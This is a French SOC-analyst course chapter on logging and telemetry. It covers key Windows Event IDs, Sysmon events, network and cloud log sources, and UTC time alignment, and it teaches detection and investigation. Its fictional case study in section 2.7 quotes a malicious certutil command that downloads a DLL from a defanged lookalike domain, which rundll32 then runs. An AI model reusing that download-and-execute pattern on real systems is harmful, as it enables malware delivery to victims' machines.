---
title: Chapitre 2 — Logging et télémétrie
source: Cyber/06 Détection & réponse/Détection & SOC/Analyste SOC.md
note: Analyste SOC
up:
- - Analyste SOC
  - ../index.md
- - Partie I — Fondations
  - index.md
---

## 2.1 Pourquoi les logs sont le carburant du SOC

Sans logs, pas de détection, pas d'investigation, pas de preuve. Chaque alerte du SIEM est construite à partir de logs. Chaque investigation pivote entre des logs de sources différentes. Chaque conclusion est étayée par des événements horodatés dans les logs. L'objectif fondamental est de répondre à trois questions : **qui** a fait **quoi**, **quand** ?

La qualité de la détection est directement proportionnelle à la qualité et à la couverture des logs. Un SOC avec un SIEM de 500 000 €/an mais des logs Windows limités au Security Log par défaut (sans Sysmon, sans commande line logging) détectera moins qu'un SOC avec un SIEM open source et une télémétrie riche. L'investissement dans les journaux est le meilleur investissement en détection.

Avant d'écrire la moindre règle, il faut donc vérifier trois choses : que l'événement **existe** (le système l'enregistre-t-il ?), qu'il **arrive** (est-il transmis au SIEM ?), et qu'il **reste assez longtemps**. Ce dernier point se néglige facilement. Mandiant mesure une présence médiane de l'attaquant de **14 jours** en 2025[^s2-mt]. Avec sept jours de conservation, le début de l'histoire a souvent disparu avant même que l'enquête commence.

L'ANSSI publie un guide complet sur l'architecture de journalisation[^s2-anssi].

## 2.2 Sources Windows — les Event IDs essentiels

Le journal Security de Windows est la source primaire pour l'authentification et l'audit de sécurité. Il peut contenir des centaines de types d'événements, mais une dizaine suffit pour l'essentiel des enquêtes. Autant les connaître par cœur : on les rencontre tous les jours.

| Event ID | Journal | En une ligne |
|---|---|---|
| **4624** | Security | Connexion réussie (+ type de connexion) |
| **4625** | Security | Échec de connexion (+ sous-code) |
| **4648** | Security | Connexion avec des identifiants saisis explicitement |
| **4672** | Security | Privilèges d'administration attribués à la connexion |
| **4688** | Security | Processus créé (+ ligne de commande si la stratégie l'active) |
| **7045** | System | Service installé |
| **4768** | Security (DC) | Ticket Kerberos initial demandé |
| **4769** | Security (DC) | Ticket de service demandé |
| **4698** | Security | Tâche planifiée créée |
| **1102** | Security | Journal Security effacé |

Chacun est détaillé ci-dessous, avec ce qu'il prouve, ce qui doit alerter, et ce qui trompe le plus souvent.

### Event ID 4624 — Successful Logon

```text
Security
→ 4624
→ Successful Logon
```


Cet événement enregistre chaque connexion réussie. Il n'a d'intérêt que si l'on lit son **type**, qui dit comment la connexion a été faite :

| Type | Sens | Exemple |
|---|---|---|
| **2** | Interactif | Session ouverte au clavier |
| **3** | Réseau | Partage de fichiers, PsExec, WMI |
| **4** | Traitement par lots | Tâche planifiée |
| **5** | Service | Démarrage d'un service |
| **7** | Déverrouillage | Retour de pause |
| **8** | Réseau, mot de passe en clair | Ancienne application web : à corriger |
| **9** | Nouveaux identifiants | `runas /netonly`, et certains *pass-the-hash* |
| **10** | Interactif à distance | Bureau à distance (RDP) |
| **11** | Interactif, identifiants en cache | Portable hors du réseau |

Pour chaque connexion étudiée, on relève le compte, le domaine, l'adresse source, le protocole (NTLM ou Kerberos) et l'identifiant de session, `TargetLogonId`. Ce dernier est précieux : il relie cette connexion aux processus lancés ensuite (4688) et à la fermeture de la session (4634).

Un type 3 depuis un poste ordinaire vers un serveur critique à 3 h du matin est un signal classique de mouvement latéral. À l'inverse, les comptes de service se connectent en type 3 toute la journée : c'est le **faux positif** le plus courant, et il faut avoir observé leur activité normale pour les reconnaître.

### Event ID 4625 — Failed Logon

```text
Security
→ 4625
→ Failed Logon
```


Un échec isolé ne dit rien, tout le monde se trompe de mot de passe. C'est la **forme** des échecs qui parle. Beaucoup d'échecs sur **un seul compte** évoquent une force brute, ou plus banalement une application qui a gardé un ancien mot de passe. Peu d'échecs sur **beaucoup de comptes**, depuis une même source, signalent une pulvérisation de mots de passe (*password spraying*) : l'attaquant essaie un ou deux mots de passe courants sur tout le monde, pour ne verrouiller personne.

![Trois nuages de points : force brute sur un compte, pulvérisation sur huit comptes, erreur humaine suivie d'une réussite](../../../../assets/analyste-soc-force-brute-pulverisation.webp)

*La forme des échecs dit presque tout. Figure du cours, données simulées.*

Le **sous-code** donne la raison exacte de l'échec, et change parfois complètement la lecture :

- `0xC0000064` : compte inexistant. En nombre, quelqu'un devine des noms ;
- `0xC000006A` : mot de passe incorrect ;
- `0xC0000234` : compte verrouillé ;
- `0xC0000072` : compte désactivé. Intéressant s'il s'agit d'un ancien salarié ;
- `0xC0000071` : mot de passe expiré.

### Event ID 4648 — Logon with Explicit Credentials

```text
Security
→ 4648
→ Logon with Explicit Credentials
```


Un processus s'est connecté avec des identifiants **donnés explicitement**, différents de ceux de la session en cours : `runas`, tâche planifiée, PsExec avec l'option `-u`. C'est un événement fréquent en fonctionnement normal[^s2-4648], qui ne justifie presque jamais une alerte à lui seul. Il est en revanche très utile pendant une enquête, parce qu'il est enregistré sur la machine **source** et nomme la cible. Il répond à la question « où est-il allé ensuite ? ».

### Event ID 4672 — Special Privileges Assigned

```text
Security
→ 4672
→ Special Privileges Assigned
```


Des privilèges d'administration ont été attribués à la session qui vient de s'ouvrir. L'événement est très bavard pour les comptes système, et l'on apprend vite à les écarter. Pour un **compte utilisateur ordinaire**, il doit trouver une explication.

### Event ID 4688 — Process Creation

```text
Security
→ 4688
→ Process Creation
```


C'est le plus utile pour repérer une exécution suspecte, **à condition** d'avoir la ligne de commande complète. Sans elle, on voit que `powershell.exe` a été lancé, jamais ce qu'il a fait, et l'enquête s'arrête là. Le réglage s'appelle « Inclure une ligne de commande dans les événements de création de processus » ; c'est la première recommandation à faire à une organisation qui débute.

Il a une contrepartie : une ligne de commande peut contenir un mot de passe tapé en clair. L'accès à ces journaux doit donc être limité.

### Event ID 7045 — Service Installed

```text
System
→ 7045
→ Service Installed
```


Un nouveau service a été installé. PsExec crée ainsi le service **PSEXESVC** sur la machine **cible**, et de nombreux malwares s'installent en service pour survivre au redémarrage. Trois détails méritent l'examen : un nom de service composé au hasard, un exécutable placé dans un dossier temporaire, ou une commande `cmd.exe /c` ou `powershell` à la place d'un vrai programme.

### Event ID 4769 — Kerberos Service Ticket Requested

```text
Security (DC)
→ 4769
→ Kerberos Service Ticket Requested
```


Un compte a demandé un ticket pour accéder à un service. C'est banal, sauf quand un seul compte demande en quelques minutes des tickets pour beaucoup de services **différents** : l'attaquant les collectionne pour casser les mots de passe hors ligne. C'est le *Kerberoasting*.

Pendant des années, on le repérait à son chiffrement, `0x17` (RC4), plus facile à casser. Ce repère perd de sa valeur : depuis les mises à jour de 2026, les contrôleurs de domaine passent à **AES par défaut**[^s2-rc4]. Une demande en RC4 devient donc rare, et d'autant plus suspecte. Mais une rafale en AES (`0x11`, `0x12`) mérite aussi l'attention, et une règle qui ne cherche que le RC4 ne la verra pas.

### Event ID 4698 — Scheduled Task Created

```text
Security
→ 4698
→ Scheduled Task Created
```


Une tâche planifiée vient d'être créée. C'est un mécanisme de persistance courant, et aussi le quotidien des logiciels légitimes. La réponse est dans le contenu XML de l'événement : quel programme est lancé, sous quel compte, et avec quel déclencheur.

### Event ID 1102 — Security Log Cleared

```text
Security
→ 1102
→ Security Log Cleared
```


Le journal Security a été effacé. L'acte de nettoyage produit ironiquement son propre événement, avec le nom du compte qui l'a commis. Ce n'est presque jamais légitime. Si les journaux sont centralisés, la copie est intacte, et l'attaquant vient seulement de signaler sa présence.

Le détail de chaque événement est dans [Analyse des journaux d'événements Windows (Event Logs)](../../../../it/windows/analyse-des-journaux-d-evenements-windows-event-logs/index.md).

## 2.3 Sysmon — le game changer de la télémétrie

Sysmon (System Monitor, Microsoft Sysinternals) est l'outil gratuit qui améliore le plus la visibilité d'un SOC sur Windows. Il produit des Event IDs riches qui comblent les lacunes du Security Log natif.

Windows 11 le propose désormais comme **fonctionnalité facultative**, sans téléchargement séparé[^s2-sys]. Voici les événements qui servent le plus :

**Event 1 (Process Create) :** plus détaillé que le 4688 — hash du binaire, ligne de commande complète, processus parent complet (pas juste le PID — le nom et le chemin du parent). C'est LA source pour la détection d'exécution suspecte.

**Event 3 (Network Connection) :** quel processus se connecte à quelle IP et sur quel port. Absent des logs Windows natifs — sans Sysmon Event 3, le SOC ne sait pas quel processus communique avec le C2.

**Event 7 (Image Loaded) :** DLL chargées par un processus — détection de DLL sideloading et de DLL injection.

**Event 8 (CreateRemoteThread) :** un processus crée un fil d'exécution dans un autre — forme classique d'injection de code.

**Event 10 (Process Access) :** accès d'un processus à un autre — détection d'accès à LSASS (credential dumping).

**Event 11 (File Create) :** fichiers créés — détection de drops de malware, de staging de données.

**Event 13 (Registry Value Set) :** valeur de registre modifiée — clés de démarrage et autres persistances.

**Event 22 (DNS Query) :** résolutions DNS par processus — quel processus résout quel domaine. Essentiel pour la corrélation processus → réseau.

La configuration Sysmon est critique. Mal réglé, il est trop bavard et noie le SIEM, ou trop pauvre et donne une fausse assurance. Deux configurations publiques servent de base, **SwiftOnSecurity** et **sysmon-modular** : elles filtrent le bruit tout en conservant les événements de haute valeur. L'ajustement à l'environnement (exclusion des applications bruyantes mais légitimes) est ensuite un travail continu.

Un piège en découle pour l'analyste. Les événements 3, 7 et 10 sont souvent filtrés, voire désactivés, parce qu'ils sont les plus volumineux. Avant de conclure « ce programme n'a établi aucune connexion », il faut **vérifier** que la configuration l'aurait enregistrée.

Pour aller plus loin : [Sysmon et ETW](../../../../it/windows/sysmon-et-etw/index.md).

## 2.4 Sources réseau

Le réseau raconte l'histoire vue de l'extérieur des machines. Un attaquant peut effacer les traces d'un poste, pas celles du pare-feu qui l'a vu passer. Chaque source ne voit toutefois qu'une partie de la scène.

Les **logs firewall** (Palo Alto, Fortinet, Check Point) montrent les flux autorisés et refusés avec IP source, IP destination, port, protocole, et volume. Ils répondent à la question « qui parle à qui ». Utilité SOC : identifier les communications inhabituelles (destinations rares, ports non standard, volumes anormaux), détecter les scans, et quantifier les flux sortants (exfiltration).

Les **logs proxy** (Zscaler, Squid, Blue Coat) montrent le contenu applicatif : URL complète, user-agent, catégorie du site, méthode HTTP (GET/POST), et volume de données. Ils voient au-delà du pare-feu : là où celui-ci voit « connexion HTTPS vers 1.2.3.4:443 », le proxy voit « POST vers hxxps://mega.nz/upload avec 2 Go de données ». Une réserve toutefois : en HTTPS, le proxy ne voit l'adresse **complète** que s'il déchiffre le trafic ; sinon, il n'a que le nom du site et le volume. Utilité SOC : identifier le C2 web, l'exfiltration vers des services de partage, et les téléchargements suspects.

Les **logs DNS** (Infoblox, Windows DNS, BIND, Pi-hole, résolveurs cloud) montrent les résolutions de domaine. Utilité SOC : identifier les domaines DGA (Domain Generation Algorithm — domaines aléatoires caractéristiques des botnets), le DNS tunneling (données encodées dans les sous-domaines), et les résolutions vers des C2 connus.

Les **logs VPN** (Fortinet, Cisco, Palo Alto GlobalProtect, Ivanti/Pulse Secure) montrent les connexions avec IP source, géolocalisation, horodatage, et durée. Utilité SOC : détecter l'impossible travel (connexion depuis Paris et Hong Kong à 1h d'intervalle), les connexions depuis des géographies inhabituelles, et l'utilisation de credentials compromises.

Les **NetFlow** (métadonnées de flux sans le contenu — source, destination, port, volume, durée) sont disponibles sur les routeurs et les switches. Utilité SOC : analyse de volume à grande échelle, détection de beaconing, et cartographie des communications internes inhabituelles.

Les **logs IDS / IPS** (Suricata, Snort, modules IPS des pare-feu) indiquent la signature d'attaque déclenchée (`attack`, `attackid`), sa sévérité, la direction et l'action : `detected` pour un IDS, `dropped` ou `blocked` pour un IPS. Utilité SOC : repérer scans, injections, brute force et trafic de botnets connus. Une détection ne prouve pas une exploitation réussie : vérifier que le service ciblé existe, qu'il est vulnérable, et ce que montrent ensuite l'EDR et le pare-feu.

Les **logs WAF** (F5, Imperva, FortiWeb, Cloudflare, AWS WAF) se placent devant les applications web et voient les requêtes HTTP déchiffrées : type d'attaque (`SQL Injection`, `XSS`…), signature, méthode, hôte, action (`Alert` ou blocage). Utilité SOC : qualifier une attaque applicative et la source qui la mène.

Les **logs web** (Apache, Nginx, IIS) enregistrent chaque requête : IP source, méthode, URI, code de statut, taille de réponse, User-Agent. Utilité SOC : confirmer ce que le WAF a laissé passer, repérer les IP les plus actives et les URI anormales. Le corps des requêtes POST n'est généralement pas journalisé, et un code `200` ne prouve pas qu'une attaque a réussi.

Le détail de chacune de ces sources, champ par champ, est dans [Analyse des journaux réseau (Network Log Analysis)](../../../../it/reseau/analyse-des-journaux-reseau-network-log-analysis/index.md).

## 2.5 Sources cloud et SaaS

Les sources cloud sont devenues aussi critiques que les sources endpoint.

**Entra ID, journaux de connexion :** chaque authentification vers les services Microsoft (M365, Azure, applications SAML/OIDC) avec IP source, géolocalisation, informations sur l'appareil, résultat de l'accès conditionnel, méthode MFA utilisée, et niveau de risque. C'est la source primaire pour la détection des compromissions d'identité cloud.

**Entra ID, journal d'audit :** les changements apportés aux comptes, aux applications et aux stratégies. C'est là que se voit la persistance dans le cloud, par exemple un secret ajouté à une application existante.

**Microsoft 365 Unified Audit Log (UAL) :** chaque action dans M365 — emails envoyés/reçus, fichiers accédés/partagés dans SharePoint/OneDrive, règles Outlook créées/modifiées, applications ajoutées, et permissions changées. C'est la source primaire pour la détection des BEC (Business Email Compromise) et des exfiltrations cloud.

**AWS CloudTrail :** les appels d'API de gestion — création d'instances, modification de groupes de sécurité, modifications de droits. Presque toute action dans AWS passe par une API, et CloudTrail en garde la trace.

Ces journaux ont des pièges que l'on découvre en général au mauvais moment :

- Entra ID possède **plusieurs** journaux de connexion : interactif, non interactif, applications, identités managées. Un jeton volé apparaît souvent dans le **non interactif**, que beaucoup oublient de collecter[^s2-entra].
- CloudTrail n'enregistre pas par défaut la lecture des objets S3. Il faut activer les **événements de données**, faute de quoi on saura qu'une clé a été utilisée, sans savoir quels fichiers ont été lus.
- Certains événements arrivent avec du retard, de quelques minutes à plusieurs heures. Une absence à l'instant T n'est pas une preuve.

## 2.6 Synchronisation horaire et fuseaux

Toutes les sources de logs doivent être synchronisées via NTP (Network Time Protocol) et tous les timestamps doivent être convertis en **UTC** avant corrélation. Sans synchronisation, la timeline multi-sources est fausse — un événement firewall en UTC et un événement proxy en heure locale Paris (UTC+1 ou UTC+2 selon la saison) créent un décalage de 1-2 heures qui rend la corrélation impossible. C'est l'une des erreurs les plus fréquentes en enquête, et l'une des plus difficiles à repérer après coup, parce que le récit reste plausible : il est simplement faux.

Le bon réflexe est de noter le fuseau de chaque source **avant** de comparer. Beaucoup de proxys et d'applications écrivent en heure locale sans le dire. En cas de doute, on cherche un événement visible dans deux sources à la fois, une connexion par exemple, et on mesure l'écart.

Il faut aussi distinguer l'heure de l'**événement** et l'heure d'**arrivée** dans le SIEM. Un portable éteint le week-end envoie tout le lundi matin : l'activité semble dater de lundi, alors qu'elle a eu lieu le vendredi soir.

## 2.7 Fil rouge — FALCONWATCH : ce que les logs montrent

> **🛡️ FALCONWATCH — Épisode 2**
>
> L'alerte de l'EDR fournit l'arbre des processus : `WINWORD.EXE` (PID 8412) → `cmd.exe` (9201) → `certutil.exe` (9215, avec `-urlcache -split -f hxxps://update-norexia[.]xyz/lib.dll`) → `rundll32.exe` (9284). Karim note immédiatement deux choses. `certutil` est un outil légitime de gestion des certificats, souvent détourné pour télécharger des fichiers. Et le domaine imite celui de Norexia. Le parent `WINWORD.EXE` désigne un document Office piégé.
>
> Il ne s'arrête pas à ce que dit l'EDR : il vérifie chaque maillon dans **une autre source**. Dans Splunk, l'événement Sysmon 1 confirme la chaîne et donne l'empreinte de chaque binaire. L'événement 22 montre que `certutil` a résolu `update-norexia[.]xyz` vers `185.xx.xx.xx`. L'événement 3 montre que `rundll32` établit ensuite une connexion HTTPS vers cette même adresse. Le proxy confirme le téléchargement de `lib.dll`, 2,4 Mo, depuis un site dont le certificat a été émis 48 heures plus tôt.
>
> Quatre sources, un seul récit. Ce n'est plus une alerte, c'est un fait.

[^s2-mt]: Google Mandiant, [M-Trends 2026](https://cloud.google.com/blog/topics/threat-intelligence/m-trends-2026).
[^s2-anssi]: ANSSI, [Recommandations de sécurité pour l'architecture d'un système de journalisation](https://messervices.cyber.gouv.fr/guides/recommandations-de-securite-pour-larchitecture-dun-systeme-de-journalisation).
[^s2-4648]: Microsoft, [4648(S): A logon was attempted using explicit credentials](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4648).
[^s2-rc4]: Microsoft, [KB5073381 — Kerberos KDC usage of RC4](https://support.microsoft.com/en-us/kb/5073381), changements liés à CVE-2026-20833.
[^s2-sys]: Microsoft, [How to enable Sysmon](https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/how-to-enable-sysmon).
[^s2-entra]: Microsoft, [Sign-in logs in Microsoft Entra ID](https://learn.microsoft.com/en-us/entra/identity/monitoring-health/concept-sign-ins).

---
